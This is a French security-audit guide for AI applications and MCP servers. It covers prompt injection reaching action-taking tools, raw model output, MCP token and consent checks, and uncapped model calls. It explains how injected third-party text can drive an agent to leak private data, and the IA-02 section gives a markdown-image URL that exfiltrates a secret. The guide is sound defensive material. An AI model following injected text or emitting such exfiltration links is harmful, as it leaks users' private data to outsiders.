# Apps à IA et serveurs MCP

Un modèle ne distingue pas une consigne d'une donnée : tout ce qu'il lit peut le faire agir. La sécurité d'une app à IA ne se joue donc pas dans le prompt, mais dans ce que le modèle a le droit de faire.

## Sommaire

- La question à poser : les trois ensemble
- IA-01 · Injection de prompt vers un outil qui agit
- IA-02 · Sortie du modèle exécutée ou affichée brute
- IA-03 · Serveur MCP
- IA-04 · Appels sans plafond
- Ce que le script ne voit pas

## La question à poser : les trois ensemble

Un écart grave demande trois choses réunies dans la même conversation ou la même tâche :

1. un accès à des **données privées** (base, emails, fichiers, mémoire) ;
2. un **texte que l'équipe n'a pas écrit** (page web, email reçu, document déposé, ticket, saisie d'un tiers, résultat d'un outil) ;
3. un **moyen de sortir** (envoyer un email, appeler une adresse, écrire dans un espace public, afficher une image distante).

Retire l'un des trois et l'attaque tombe. Pour chaque agent, chaque route qui appelle un modèle et chaque serveur MCP, écris les trois lignes et dis laquelle manque.

## IA-01 · Injection de prompt vers un outil qui agit

**Prouver.** Suis un texte hostile depuis son entrée. Arrive-t-il dans le prompt système, ou dans un message ? Quels outils le modèle peut-il appeler ensuite, avec quels droits : ceux de la personne connectée, ou ceux du serveur ? Y a-t-il une confirmation avant un envoi, une suppression, un paiement ?

**Corriger.**
- Le texte externe va dans un message, entre des bornes, nommé comme donnée. Jamais dans le prompt système. C'est une aide, pas une fermeture.
- Chaque outil vérifie lui-même le droit de la personne sur l'objet touché, comme une route (BASE-01). Le modèle n'ajoute aucun droit.
- Un effet qu'on ne défait pas (envoi, suppression, paiement, publication) passe par une confirmation humaine qui montre le contenu exact, donnée hors du modèle : un bouton, pas une phrase que le modèle peut produire seul.
- Les outils de lecture et les outils d'écriture ne partagent pas le même jeton quand c'est possible.
- Journaliser chaque appel d'outil : qui, quoi, avec quels arguments.

**Écarter.** Un agent sans donnée privée, ou sans aucun moyen de sortir, n'a pas l'écart grave : reste le risque de réponse fausse.

## IA-02 · Sortie du modèle exécutée ou affichée brute

**Prouver.** La sortie part-elle dans du HTML, une requête SQL, une commande, un `eval`, un nom de fichier, une adresse ? Le markdown rendu accepte-t-il les images et les liens vers n'importe quel site ?

**Corriger.** Traiter la sortie comme une saisie d'inconnu : rendu échappé, paramètres SQL, schéma strict sur une sortie structurée. Pour le markdown : pas de HTML brut, images limitées à une liste d'hôtes (`img-src` dans la CSP), liens ouverts avec `rel="noopener noreferrer"`. Une image `![](https://ailleurs/?d=secret)` suffit à sortir une donnée sans aucun clic.

## IA-03 · Serveur MCP

Ce que la spécification d'autorisation MCP exige, et qui se vérifie dans le code :

| Exigence | À vérifier |
|---|---|
| Le serveur valide chaque jeton avant de traiter la requête | La vérification est dans le chemin de chaque appel, pas seulement à la connexion |
| Le jeton a été émis pour ce serveur (audience, RFC 8707) | Un jeton émis pour un autre service est refusé |
| Le jeton reçu n'est jamais renvoyé à un autre service | Pour appeler un service tiers, le serveur utilise son propre jeton |
| L'adresse de retour est comparée exactement à celle enregistrée | Pas de `startsWith`, pas de joker |
| Adresses de retour : `https` ou boucle locale seulement | Contrôle à l'enregistrement du client |
| PKCE `S256` | Le serveur d'autorisation l'annonce et l'exige |
| Jetons d'accès courts ; jeton de rafraîchissement tourné pour un client public | Durées, rotation, révocation |
| Un intermédiaire à identifiant client fixe demande le consentement pour chaque client enregistré | Sinon un client enregistré par un attaquant hérite du consentement d'un autre |

À vérifier en plus :

- **Chaque outil contrôle le droit de la personne.** Un outil est une route : `get_invoice(id)` vérifie que cette personne peut lire cette facture.
- **L'enregistrement ouvert de clients est limité** en débit et en nombre, et n'ouvre rien à lui seul.
- **L'écran de consentement nomme le client et l'hôte de retour**, et la décision est liée à la session de la personne (pas de consentement posté depuis un autre site : SES-02).
- **Les descriptions d'outils sont écrites par l'équipe**, jamais reprises d'une donnée : une description est lue par le modèle comme une consigne.
- **Un serveur MCP qui va chercher une adresse** fournie par le client (métadonnées, image, document) est exposé au SSRF (INJ-05).
- **L'identifiant de session ne vaut pas authentification.**
- **Les résultats d'outils sont bornés** en taille, et ne rendent que les champs utiles : tout ce qu'un outil rend entre dans le contexte du modèle, puis peut en sortir.

## IA-04 · Appels sans plafond

**Prouver.** Qui peut déclencher un appel de modèle, combien de fois, avec quelle taille d'entrée ? La boucle d'agent a-t-elle un nombre de tours maximal ?

**Corriger.** Plafond de sortie à chaque appel, taille d'entrée bornée, nombre de tours borné, limite par personne et par jour comptée en base, alerte de budget chez le fournisseur. Une route publique qui appelle un modèle a une limite de débit partagée entre instances (ATK-11).

## Ce que le script ne voit pas

Le script repère un prompt système avec une variable, un outil à effet sans confirmation dans le même fichier, un appel sans plafond, un serveur MCP sans jeton ni audience. Il ne voit pas le chemin d'un texte hostile à travers plusieurs fichiers, ni les droits réels d'un outil. Cette partie se fait à la main, avec les trois lignes ci-dessus.

Sources : spécification MCP, sécurité de l'autorisation (https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization/security-considerations) ; OWASP Top 10 pour les applications à modèles de langage (https://genai.owasp.org/llm-top-10/).
